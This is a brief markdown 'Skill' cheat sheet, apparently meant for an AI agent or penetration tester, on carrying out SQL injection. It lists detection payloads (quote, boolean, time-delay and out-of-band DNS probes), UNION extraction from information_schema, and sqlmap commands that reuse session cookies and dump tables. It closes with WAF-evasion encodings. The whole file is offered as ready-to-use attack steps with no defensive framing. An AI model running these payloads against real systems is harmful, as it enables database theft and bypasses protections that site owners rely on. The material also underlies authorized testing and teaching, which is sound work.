# Skill: SQL Injection

## Detection
Error-based: inject single quote, check for SQL errors
Boolean-based: inject AND 1=1 vs AND 1=2, compare responses
Time-based: inject ; SLEEP(5) or WAITFOR DELAY 0:0:5
OOB: inject DNS lookup to Collaborator

## MySQL Union Extraction
Determine columns: ORDER BY 1,2,3... until error
Find visible columns: inject NULL,NULL,NULL
Extract: inject union SELECT null,table_name,null FROM information_schema.tables

## SQLMap Workflow
Basic: sqlmap -u "URL?id=1" --dbs
With cookie: sqlmap -u URL --cookie "session=TOKEN" --dbs
POST: sqlmap -u URL --data "id=1" --dbs
Dump: sqlmap -u URL -D dbname -T tablename --dump

## WAF Bypass Techniques
Space substitution: use /**/, %09, %0a
Case variation: sElEcT, UnIoN
URL encoding: %53%45%4c%45%43%54
Comments: SELECT/**/FROM/**/users
Hex encoding: SELECT 0x61646d696e